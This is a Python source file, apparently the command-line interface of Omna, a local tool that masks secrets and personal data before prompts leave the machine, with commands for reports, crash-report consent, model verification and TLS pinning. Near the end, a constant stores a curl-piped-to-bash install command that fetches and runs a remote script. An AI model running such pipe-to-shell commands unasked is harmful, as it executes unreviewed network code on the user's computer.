    s.under("", "Nothing is sent anywhere. To make a file with counts only, for your company:",
            "    `omna report --export report.json`", "Undo:  `omna enroll --forget`").show()
    return 0


def _open_page(a, page: str, name: str) -> int:
    """Open one of the pages the daemon serves in the browser. It has to be
    running: say so plainly rather than opening a dead tab. The page is
    token-protected (#134); the token lives in a 0600 file."""
    import webbrowser

    if not _health(a.port):
        return _oops(f"The {name} cannot open: Omna isn't running", "Turn it on:  `omna start -d`", "Then run this again.", rc=1)
    url = f"{config.base_url(a.port)}/omna/{page}#k={config.dashboard_token()}"
    if webbrowser.open(url):
        return _say("ok", f"The {name} is opening in your browser", "The page is on this computer only. Nothing goes on the internet.")
    s = Screen()
    s.note("Omna could not open your browser", f"Copy this address into it, to see the {name}:")
    s.link(url).show()
    return 0


def cmd_dashboard(a) -> int:
    return _open_page(a, "dashboard", "dashboard")


def cmd_mappings(a) -> int:
    """Every value Omna has masked, real values hidden until clicked."""
    return _open_page(a, "mappings", "mappings review screen")


def cmd_receipts(a) -> int:
    """One line per message you sent, never a real value."""
    return _open_page(a, "receipts", "Receipts page")


def cmd_report(a) -> int:
    from . import report

    if getattr(a, "merge", None):
        shares = []
        for path in a.merge:
            try:
                shares.append(json.loads(Path(path).read_text()))
            except FileNotFoundError:
                return _oops(f"There is no such file: {path}", rc=1)
            except json.JSONDecodeError as e:
                return _oops(f"{path} is not valid JSON", str(e), rc=1)
        try:
            merged = report.merge(shares)
        except ValueError as e:
            return _oops("These files cannot be added up", str(e), rc=1)
        print(report.to_json(merged) if a.json else report.render_merge_text(merged))
        return 0

    d = report.build(days=a.days)
    if getattr(a, "export", None):
        payload = report.share(d)
        if not payload["org"] and not payload["dept"]:
            s = Screen(sys.stderr)
            s.note("This computer isn't enrolled, so the file has no company or department in it", "To add them, run this first:",
                   "    `omna enroll --org \"Acme Inc\" --dept engineering`").show()
        Path(a.export).write_text(report.to_json(payload) + "\n")
        return _say("ok", "The counts are saved", a.export, "It holds counts only: no messages, no real values.")
    if a.json:
        print(report.to_json(d))
        return 0
    if a.html:
        with open(a.html, "w", encoding="utf-8") as f:
            f.write(report.render_html(d))
        return _say("ok", "Your report is saved", a.html, "Open it in your browser. It holds counts only, never a real value.")
    print(report.render_text(d))
    return 0


def cmd_crash(a) -> int:
    """What broke on THIS machine, and who (if anyone) has seen it.

    The local copy is always the source of truth: sending never deletes it, so
    the person can check afterwards exactly what left.
    """
    from . import crashsend

    if a.always or a.never:
        crashlog.remember_choice(bool(a.always))
        if a.always:
            n = crashsend.send_pending()
            return _say("ok", "Crash reports are sent to Omna from now on", *([f"{_count(n, 'report')} sent just now."] if n else []),
                        "They are masked first: never your messages, never a real value.", "Stop it:  `omna crash --never`")
        return _say("ok", "Crash reports will never be sent", f"They stay on this computer, for you to read: {_tilde(crashlog.path())}",
                    "Change it:  `omna crash --always`")
    if a.clear:
        crashlog.clear()
        return _say("ok", "The crash list is empty now")
    rows = crashlog.tail(200)
    if not rows:
        return _say("ok", "No crashes", "Omna has recorded none on this computer. Nothing has been sent anywhere.")

    if a.show or a.issue:
        n = a.show or len(rows)
        if not 1 <= n <= len(rows):
            return _oops(f"There is no crash number {n}", f"Pick a number from 1 to {len(rows)}.", rc=1)
        row = rows[n - 1]
        if a.issue:
            url = crashlog.issue_url(row)
            _say("topic", "A page on GitHub opens with this report filled in", "It is already masked, and it is exactly what you see here.",
                 "Close the page to send nothing.")
            _print_crash(row)
            if sys.platform == "darwin":
                subprocess.run(["open", url], check=False)
            else:
                Screen().link(url).show()
            return 0
        _print_crash(row)
        return 0

    if a.send:
        pending = crashlog.unsent()
        if not pending:
            return _say("ok", "Nothing is waiting", "Every report here has already been sent.")
        n = crashsend.send_now(pending)
        if n:
            return _say("ok", f"{_count(n, 'report')} sent. Thank you.", "Your own copy is unchanged:  `omna crash`")
        return _oops("Omna could not reach omna.dev", "Nothing was sent. It will try again later.", rc=1)

    s = Screen()
    s.topic(f"{_count(len(rows), 'crash', 'crashes')} recorded on this computer")
    s.gap()
    s.lines.append(f"  {s.D}{'No.':<5}{'When':<18}{'Sent':<6}What{s.R}")
    for i, r in enumerate(rows, 1):
        s.columns(f"{i:<5}{_when(r.get('ts', '')):<18}{'yes' if r.get('sent') else 'no':<6}",
                  clean(f"{r.get('error', '')}  ({r.get('where', '')})"))
    s.say({"on": "They are sent automatically.", "off": "They are never sent.",
           "unset": "They were not sent: you have not been asked yet."}[Policy.load().crash_reports]
          + " Omna masked them before saving.")
    s.commands([("omna crash --show 1", "Read one in full"), ("omna crash --send", "Send the waiting ones now"),
                ("omna crash --always", "Send them automatically from now on"), ("omna crash --never", "Never send them"),
                ("omna crash --issue", "Report one on GitHub yourself")], indent=2)
    s.show()
    return 0


def _print_crash(r: dict) -> None:
    s = Screen()
    s.topic("The crash")
    s.rows([("When", r.get("ts")), ("Where", clean(r.get("where"))), ("Error", clean(r.get("error"))), ("Message", clean(r.get("message"))),
            ("Versions", f"Omna {r.get('plugin')}, engine {r.get('engine')}, Python {r.get('python')}, {r.get('os')}")])
    s.topic("Where in the code", *(f"{f.get('file')}:{f.get('line')} in {f.get('fn')}" for f in r.get("traceback", [])))
    s.show()


def cmd_verify_model(a) -> int:
    """Re-hash the on-device Contextual model and compare it to what this
    engine was built against (#135).

    The model is the thing that decides what counts as private data, so a
    swapped one could simply stop detecting. This is the command a security
    review runs; it does the full hash every time, never a cached answer.
    """
    import omna_pii_mask

    if not hasattr(omna_pii_mask, "verify_model"):
        return _oops("This masking engine cannot check its models", f"Engine {omna_pii_mask.version()} is too old. Update Omna.", rc=1)
    try:
        from . import smart as smart_models

        rows = smart_models.verify_models()
    except TypeError:  # an engine wheel older than the two-model one (< 0.2.17)
        rows = [{**r, "model": "openai-privacy-filter"} for r in omna_pii_mask.verify_model()]
    names = {"compact": "Kiji", "openai-privacy-filter": "OpenAI privacy filter"}
    missing = [r for r in rows if r["detail"] == "not downloaded"]
    bad = [r for r in rows if not r["ok"] and r not in missing]
    s = Screen()
    if len(missing) == len(rows):
        s.off("The smart masking models are not downloaded yet", "There is nothing to check. They download when you turn smart masking on:",
              "    `omna smart on`", "Omna checks every file while it downloads.")
    elif bad:
        s.bad(f"{_count(len(bad), 'model file')} FAILED the check",
              "A model on this computer is not the one Omna was built with. Delete it and let Omna download it again.")
    else:
        s.ok("The smart masking models are the right ones", "Every downloaded file is exactly the one Omna was built with.")
    if len(missing) != len(rows):
        for r in rows:
            s.rows([(r["file"], f"{names.get(r['model'], r['model'])}: {'right' if r['ok'] else r['detail']}")], width=26,
                   mark="ok" if r["ok"] else "off" if r in missing else "bad")
    s.show()
    return 1 if bad else 0


def cmd_tls(a) -> int:
    """Show or change how Omna verifies the AI provider on the way OUT.

    Worth a command of its own because this is the leg people forget: Omna
    opens your request, so if something could impersonate the provider to
    Omna, it would receive a masked prompt AND your real API key.
    """
    from . import upstream_tls

    pol = Policy.load()
    host = (a.host or "").lower()
    if a.action in ("pin", "unpin") and not host:
        return _oops("Which address?", f"For example:  `omna tls {a.action} api.anthropic.com`", rc=1)
    if a.action in ("strict", "default"):
        pol.tls_strict = a.action == "strict"
        when = _save_policy(pol, a)
        if pol.tls_strict:
            return _say("ok", "Strict check is ON", "Omna trusts only the public list of certificates that comes with it, "
                        "not the ones added to this computer.", when, "", "Undo:  `omna tls default`")
        return _say("ok", "The normal check is on", "Omna trusts the certificates this computer trusts.", when)
    if a.action == "pin":
        try:
            pins = upstream_tls.fetch_pins(host)
        except OSError as e:
            return _oops(f"Omna could not reach {host}", str(e), rc=1)
        if not pins:
            return _oops(f"{host} showed no certificate", rc=1)
        s = Screen()
        s.topic(f"The keys {host} shows right now")
        for i, pin in enumerate(pins):
            s.under(pin, "    " + ("changes often" if i == 0 else "changes rarely, safer to lock"))
        if a.save:
            pol.tls_pins[host] = pins
            s.ok(f"Locked {_count(len(pins), 'key')} for {host}", _save_policy(pol, a), f"Undo:  `omna tls unpin {host}`")
        else:
            s.note("Nothing was saved. Read this first:",
                   "With a lock, Omna REFUSES to send when the certificate changes, and AI companies do change them. "
                   "You would then have to run this again.", "", f"Lock it:  `omna tls pin {host} --save`")
        s.show()
        return 0
    if a.action == "unpin":
        if pol.tls_pins.pop(host, None) is None:
            return _say("off", f"{host} was not locked", "Nothing changed.")
        return _say("ok", f"{host} is not locked any more", _save_policy(pol, a))

    s = Screen()
    s.topic("How Omna makes sure it talks to the real AI company")
    if pol.tls_strict:
        s.ok("Strict check is ON", "Omna trusts only the public list of certificates that comes with it.")
    else:
        s.ok("The normal check is on", "Omna trusts the certificates this computer trusts.")
    if pol.tls_pins:
        s.ok("Locked addresses")
        s.rows([(h, _count(len(p), "key")) for h, p in sorted(pol.tls_pins.items())])
        s.under("If one stops working, its certificate changed. Lock it again:", "    `omna tls pin HOST --save`")
    else:
        s.off("No address is locked to one key  (normal)", "A lock breaks your AI tool when the company changes its certificate.")
    s.gap()
    s.commands([("omna tls strict", "Trust only the public list"), ("omna tls default", "Trust what this computer trusts"),
                ("omna tls pin HOST", "Show the keys of an address (add --save to lock)"),
                ("omna tls unpin HOST", "Take a lock off")], indent=2)
    s.show()
    return 0


def cmd_welcome(a) -> int:
    from . import smart as smart_models
    from . import welcome

    welcome.show(MAIN_COMMANDS, mac=sys.platform == "darwin", restart=a.restart,
                 new_window=a.new_window, smart=Policy.load().smart == "on",
                 privacy_filter=smart_models.PRIVACY_FILTER in smart_models.models_here())
    return 0


def cmd_version(a) -> int:
    from .engine import engine_version
    from .proxy import __version__

    s = Screen()
    if not s.fancy:                         # scripts read this one line
        print(f"omna-plugin {__version__} (engine {engine_version()})")
        return 0
    s.topic(f"Omna {__version__}", f"masking engine {engine_version()}")
    _status_new(s)
    s.show()
    return 0


# The 9 main commands, in the owner's words (2026-12-25): ONE list, printed by
# `omna help` and by the welcome screen after install. Every other command
# keeps working; `omna help all` lists them all.
MAIN_COMMANDS = (
    ("omna status", "Is Omna on, and what is protected?"),
    ("omna report", "Your proof report: what was hidden"),
    ("omna log", "The latest records"),
    ('omna allow "WORD"', "Never hide: leave this word or value visible"),
    ('omna mask-always "WORD"', "Always mask: hide this word or value every time"),
    ("omna smart on|off", "Smart masking on or off (for work about people)"),
    ("omna stop", "Turn Omna off"),
    ("omna start -d", "Turn Omna back on"),
    ("omna uninstall", "Remove Omna and its data from this Mac"),
)


class _Parser(argparse.ArgumentParser):
    """`--help` keeps working on every command, but no screen names it
    (owner 2026-12-25: people see only `omna help`)."""

    def __init__(self, *args, **kw):
        super().__init__(*args, **{**kw, "add_help": False})
        self.add_argument("-h", "--help", action="help", help=argparse.SUPPRESS)

    def format_help(self) -> str:
        """`omna help status`: what it does, then its options, one per line."""
        s = Screen()
        rows = []
        usage = [self.prog]
        for x in self._actions:
            if x.help == argparse.SUPPRESS:
                continue
            name = "|".join(map(str, x.choices)) if x.choices else x.metavar if isinstance(x.metavar, str) else x.dest.upper()
            if x.option_strings:
                word = max(x.option_strings, key=len) + ("" if x.nargs == 0 else f" {name}")
                rows.append((f"`{word}`", x.help or _PLAIN_OPTIONS.get(x.dest, "")))
            else:
                usage.append(name if x.nargs is None else f"[{name}]")
                if x.help:
                    rows.append((name, x.help))
        s.topic(self.prog, *([self.description] if self.description else []))
        s.under("", "Type:  `" + " ".join(usage) + "`")
        if rows:
            s.topic("You can add")
            s.rows(rows, width=24)
        return s.text() + "\n"

    def error(self, message: str):
        """A wrong option or a missing word: what is wrong and where to look."""
        name = self.prog.removeprefix("omna").strip()
        for theirs, ours in (("the following arguments are required: ", "A word is missing: "),
                             ("unrecognized arguments: ", "Omna does not know: ")):
            if message.startswith(theirs):
                rest = message.removeprefix(theirs)
                message = ours + (rest.upper() if ours.startswith("A word") else rest)
        _oops("Omna did not understand that", message[:1].upper() + message[1:] + ".",
              f"How to use it:  `omna help{' ' + name if name else ''}`")
        raise SystemExit(2)


def build_parser() -> argparse.ArgumentParser:
    p = _Parser(prog="omna", description="Omna — mask secrets and PII before a prompt leaves your machine.")
    sub = p.add_subparsers(dest="cmd", required=True, metavar="COMMAND")

    def add_port(sp):
        sp.add_argument("--port", type=int, default=config.DEFAULT_PORT)

    s = sub.add_parser("start", help="Turn Omna on (with -d, in the background)"); add_port(s)
    s.add_argument("-d", "--daemon", action="store_true", help="in the background, so you can close the window")
    s.add_argument("--smart", action="store_true", help="with smart masking on")
    s.add_argument("--no-restore-secrets", action="store_true", help="never put secrets back, not even in the answers you read. An agent can then not edit a line that holds a key. Saved")
    s.add_argument("--restore-secrets", action="store_true", help="undo that. Saved")
    s.set_defaults(fn=cmd_start)
    s = sub.add_parser("stop", help="Turn Omna off"); add_port(s); s.set_defaults(fn=cmd_stop)
    s = sub.add_parser("restart-worker", help="Finishes a restart"); add_port(s)
    s.add_argument("--smart", action="store_true"); s.add_argument("--no-restore-secrets", action="store_true")
    s.set_defaults(fn=cmd_restart_worker)
    s = sub.add_parser("ensure", help="Starts Omna before a Claude Code chat"); add_port(s)
    s.add_argument("--smart", action="store_true"); s.set_defaults(fn=cmd_ensure)
    s = sub.add_parser("status", help="Is Omna on, and what is protected?"); add_port(s)
    s.add_argument("--details", action="store_true", help="everything, for when something is wrong")
    s.set_defaults(fn=cmd_status)
    s = sub.add_parser("log", help="The latest records")
    s.add_argument("-n", type=int, default=None,
                   help="how many records (normally 20, or all of them with a date)")
    s.add_argument("--since", type=_log_date, metavar="DATE",
                   help="from this day on")
    s.add_argument("--until", type=_log_date, metavar="DATE",
                   help="up to this day")
    s.add_argument("--verify", action="store_true",
                   help="check that no record was changed")
    s.add_argument("--json", action="store_true",
                   help="for a program to read")
    s.set_defaults(fn=cmd_log)
    s = sub.add_parser("mask", help="Try it: shows a text the way an AI would see it")
    s.add_argument("text", nargs="*"); s.add_argument("--smart", action="store_true"); s.add_argument("--counts", action="store_true")
    s.add_argument("--explain", action="store_true", help="also say what was hidden, and why something was not")
    s.add_argument("--realistic", action="store_true", help="with realistic made-up values")
    add_port(s)
    s.set_defaults(fn=cmd_mask)
    s = sub.add_parser("style", help="What the AI sees instead: a number or a made-up value")
    s.add_argument("value", nargs="?", choices=list(STYLES),
                   help="tokens = numbered (normal), realistic = made-up")
    add_port(s); s.set_defaults(fn=cmd_style)
    s = sub.add_parser("smart", help="Smart masking on or off (for work about people)")
    s.add_argument("state", nargs="?", choices=["on", "off"]); add_port(s); s.set_defaults(fn=cmd_smart)
    s = sub.add_parser("privacy-filter", help="The second smart masking model on or off")
    s.add_argument("state", nargs="?", choices=["on", "off"]); add_port(s); s.set_defaults(fn=cmd_privacy_filter)
    s = sub.add_parser("tool-calls", help="Your real values in an AI agent's commands and files")
    s.add_argument("kind", nargs="?", choices=["secrets", "personal"]); s.add_argument("state", nargs="?", choices=["on", "off"])
    s.set_defaults(fn=cmd_tool_calls)
    s = sub.add_parser("categories", help="The kinds of details Omna hides; turn one off or on")
    s.add_argument("action", nargs="?", choices=["on", "off"]); s.add_argument("names", nargs="*"); add_port(s)
    s.set_defaults(fn=cmd_categories)
    s = sub.add_parser("allow", help="Never hide: leave this word or value visible"); s.add_argument("value"); s.set_defaults(fn=cmd_allow)
    s = sub.add_parser("mask-always", help="Always mask: hide this word or value every time")
    s.add_argument("value"); s.add_argument("--label", default="CLIENT", help="what the AI sees instead, like CLIENT")
    s.set_defaults(fn=cmd_mask_always)
    s = sub.add_parser("forget", help="Forget every value hidden so far"); s.set_defaults(fn=cmd_forget)
    s = sub.add_parser("init", help="Set up Omna, or repair the setup"); add_port(s)
    s.add_argument("--project", action="store_true", help="write Claude Code's setting in this folder; the rest of the computer is set up as always")
    s.add_argument("--no-system", dest="no_system", action="store_true", help="coding tools only, not the whole Mac")
    s.add_argument("--details", action="store_true", help="show every step and every command it runs")
    s.set_defaults(fn=cmd_init)
    s = sub.add_parser("uninstall", help="Remove Omna and its data",
                       description="Puts the settings of this computer and of Claude Code back, and deletes Omna's data "
                       "(~/.omna) and the program. One key stays in your Keychain, so your records continue if you install "
                       "Omna again. Reports you saved yourself stay too.")
    s.add_argument("--details", action="store_true", help="show every command it runs")
    s.add_argument("--project", action="store_true", help="also clean Claude Code's setting in this folder; Omna is still removed from the whole computer"); s.set_defaults(fn=cmd_uninstall)
    s = sub.add_parser("menubar", help="Show the O icon in the menu bar"); add_port(s); s.set_defaults(fn=cmd_menubar)
    s = sub.add_parser("report", help="Your proof report: what was hidden")
    s.add_argument("--days", type=int, default=7); s.add_argument("--json", action="store_true"); s.add_argument("--html", metavar="FILE")
    s.add_argument("--export", metavar="FILE", help="save the counts only, to give to your company")
    s.add_argument("--merge", nargs="+", metavar="FILE", help="add up such files from many computers")
    s.set_defaults(fn=cmd_report)
    s = sub.add_parser("dashboard", help="Today, live")
    add_port(s); s.set_defaults(fn=cmd_dashboard)
    s = sub.add_parser("mappings", help="Every hidden value and its stand-in")
    add_port(s); s.set_defaults(fn=cmd_mappings)
    s = sub.add_parser("receipts", help="One line for every message you sent")
    add_port(s); s.set_defaults(fn=cmd_receipts)
    s = sub.add_parser("enroll", help="Put a company name on this computer's reports")
    s.add_argument("--org", default="", help="the company")
    s.add_argument("--dept", default="", help="the department")
    s.add_argument("--key", default="", help="join your company: from the install line")
    s.add_argument("--team", default="", help="your team in it")
    s.add_argument("--service", default="", help="from the install line")
    s.add_argument("--service-key", default="", help="from the install line")
    s.add_argument("--forget", action="store_true", help="leave the company, take the names off")
    s.set_defaults(fn=cmd_enroll)
    s = sub.add_parser("tools", help="Your coding tools, on or off"); s.set_defaults(fn=cmd_tools)
    s = sub.add_parser("enable", help="Turn a coding tool on"); s.add_argument("tool"); add_port(s); s.set_defaults(fn=cmd_enable)
    s = sub.add_parser("disable", help="Turn a coding tool off"); s.add_argument("tool"); add_port(s); s.set_defaults(fn=cmd_disable)
    s = sub.add_parser("apps", help="Which apps skip Omna"); s.set_defaults(fn=cmd_apps)
    s = sub.add_parser("bypass", help="Let an app skip Omna"); add_port(s)
    s.add_argument("kind", choices=["app"]); s.add_argument("name"); s.set_defaults(fn=cmd_bypass)
    s = sub.add_parser("capture", help="Also check an app that goes around Omna"); add_port(s)
    s.add_argument("kind", choices=["app"]); s.add_argument("name")
    s.add_argument("--off", action="store_true", help="undo it"); s.set_defaults(fn=cmd_capture)
    s = sub.add_parser("hosts", help="The AI websites Omna checks; add or take out one"); add_port(s)
    s.add_argument("action", nargs="?", choices=["add", "remove"]); s.add_argument("host", nargs="?")
    s.set_defaults(fn=cmd_hosts)
    s = sub.add_parser("crash", help="Omna's own crashes, kept on this computer")
    s.add_argument("--show", type=int, metavar="N", help="read crash number N in full")
    s.add_argument("--send", action="store_true", help="send the waiting ones now")
    s.add_argument("--issue", action="store_true", help="report it on GitHub yourself")
    s.add_argument("--always", action="store_true", help="send them automatically from now on")
    s.add_argument("--never", action="store_true", help="never send them")
    s.add_argument("--clear", action="store_true", help="empty the list")
    s.set_defaults(fn=cmd_crash)
    s = sub.add_parser("verify-model", help="Check that the smart masking models are the real ones")
    s.set_defaults(fn=cmd_verify_model)
    s = sub.add_parser("tls", help="How Omna checks it talks to the real AI company")
    s.add_argument("action", nargs="?", choices=["strict", "default", "pin", "unpin"])
    s.add_argument("host", nargs="?")
    s.add_argument("--save", action="store_true", help="with pin: really lock it")
    add_port(s); s.set_defaults(fn=cmd_tls)
    s = sub.add_parser("version", help="Which version you have"); s.set_defaults(fn=cmd_version)
    s = sub.add_parser("welcome", help="The welcome screen from the install")
    s.add_argument("--restart", action="store_true", help="also say: restart your AI apps and browsers")
    s.add_argument("--new-window", action="store_true", help="also say: open a new Terminal window first")
    s.set_defaults(fn=cmd_welcome)
    return p


def _command_helps() -> list[tuple[str, str]]:
    sub = next(a for a in build_parser()._actions if isinstance(a, argparse._SubParsersAction))
    return [(a.dest, a.help or "") for a in sub._choices_actions]


def all_commands() -> list[str]:
    return [name for name, _ in _command_helps()]


HELP_TOPICS = (
    ("Every day", ("status", "report", "log", "start", "stop")),
    ("What Omna hides", ("allow", "mask-always", "smart", "privacy-filter", "categories", "style", "tool-calls", "forget")),
    ("Pages in your browser", ("receipts", "mappings", "dashboard")),
    ("Your tools and apps", ("tools", "enable", "disable", "apps", "bypass", "capture", "hosts")),
    ("Set up and remove", ("init", "uninstall", "menubar", "welcome", "version", "enroll")),
    ("Check and repair", ("mask", "crash", "verify-model", "tls")),
    ("Omna runs these itself", ("ensure", "restart-worker")),
)


def help_text() -> str:
    """`omna help`: the 9 main commands."""
    s = Screen()
    s.topic("Omna")
    s.lines.append("  Mask it. Prove it.")
    s.topic("Commands you will use")
    s.commands(MAIN_COMMANDS)
    s.under("", "Every command:  `omna help all`")
    return s.text()


def help_all_text() -> str:
    """`omna help all`: every command, one line each, by topic."""
    what = dict(_command_helps())
    s = Screen()
    for title, names in HELP_TOPICS:
        s.topic(title)
        s.commands([(f"omna {n}", what[n]) for n in names], width=22)
    s.say("The options of one command:  `omna help COMMAND`")
    return s.text()


def maybe_ask_about_crashes(cmd: str) -> None:
    """Ask the one crash-reporting question, at the right moment or not at all.

    Four gates, all of which must pass (#132):
      - something actually broke and has not been sent;
      - we have never asked (a "no" is final);
      - there is a real terminal — never prompt a script, a hook, or a daemon;
      - this is not `ensure`, which the Claude Code SessionStart hook runs, and
        which must stay silent because anything it prints becomes model context.
    After a yes, anything still pending is sent immediately.
    """
    if cmd in ("ensure", "menubar", "start", "uninstall"):   # uninstall: the program is gone by now
        return
    try:
        if not (sys.stdin.isatty() and sys.stderr.isatty()):
            return
        if not crashlog.should_ask():
            if crashlog.may_send():
                from . import crashsend

                crashsend.send_pending()
            return
        from . import crashsend

        if crashsend.ask_and_remember(crashlog.unsent()):
            crashsend.send_pending()
    except Exception:
        return  # consent plumbing must never break a command


def main(argv: list[str] | None = None) -> int:
    args = sys.argv[1:] if argv is None else argv
    config.tidy_no_proxy()  # a "[::1]" in NO_PROXY used to crash every httpx call (Muse B1)
    if args[:1] == ["native-host"]:
        # Chrome runs this for Omna for Chrome (finding 6) with arguments of
        # its own (the caller's origin; a window handle on Windows), so it is
        # handled before argparse, which would refuse them.
        return extension_auth.native_host_main(args[1:])
    if args in (["--version"], ["-V"]):
        return cmd_version(None)           # B28
    # One help command (owner 2026-12-25): `omna help` and `omna help all`.
    # `--help` / `-h` print the same two screens; no screen names them.
    helps, alls = {"help", "--help", "-h"}, {"all", "--all"}
    if not args or (len(args) == 1 and args[0] in helps):
        print(help_text())
        return 0
    if len(args) == 2 and set(args) & helps and set(args) & alls:
        print(help_all_text())
        return 0
    if len(args) == 2 and args[0] == "help":
        args = argv = [args[1], "--help"]      # `omna help status`
    parser = build_parser()
    if args and not args[0].startswith("-"):
        # A typo gets one helpful line, not the whole usage wall (client test 2026-11-21, #21).
        cmds = next((list(x.choices) for x in getattr(parser, "_actions", [])
                     if isinstance(x, argparse._SubParsersAction)), None)
        if cmds and args[0] not in cmds:
            import difflib
            near = difflib.get_close_matches(args[0], cmds, n=1)
            return _oops(f"Omna has no command '{args[0]}'", *([f"Did you mean:  `omna {near[0]}`"] if near else []),
                         "Every command:  `omna help all`")
    a = parser.parse_args(argv)
    try:
        rc = a.fn(a)
        maybe_ask_about_crashes(a.cmd)
        return rc
    except (KeyboardInterrupt, SystemExit):
        raise
    except BrokenPipeError:
        # The output was cut short (`omna log | head`): not a crash (client
        # test 2026-11-21, #20). Point stdout at nowhere so Python's own flush
        # at exit does not raise again.
        try:
            sys.stdout = open(os.devnull, "w")
        except OSError:
            pass
        return 0
    except BaseException as e:
        # Record it locally (masked, never sent — see crashlog.py) and then let
        # it surface exactly as it would have, so nothing is swallowed.
        crashlog.record(e, where=f"cli:{a.cmd}")
        _oops("Omna hit a problem and stopped", "It is written down on this computer only. Nothing was sent anywhere.", "See it:  `omna crash`")
        raise


def _oops(title: str, *under: str, rc: int = 2) -> int:
    """A command that could not do what was asked: what is wrong, then what to type."""
    _say("bad", title, *under, out=sys.stderr)
    return rc


_PLAIN_OPTIONS = {"port": "Omna's address on this computer (normally 7788)", "days": "how many days back (normally 7)",
                  "json": "for a program to read", "html": "save it as a web page",
                  "smart": "use smart masking for this", "counts": "also say how many of each kind were hidden"}


COME_BACK = "curl -fsSL https://omna.dev/cli/install.sh | bash"


if __name__ == "__main__":
    sys.exit(main())
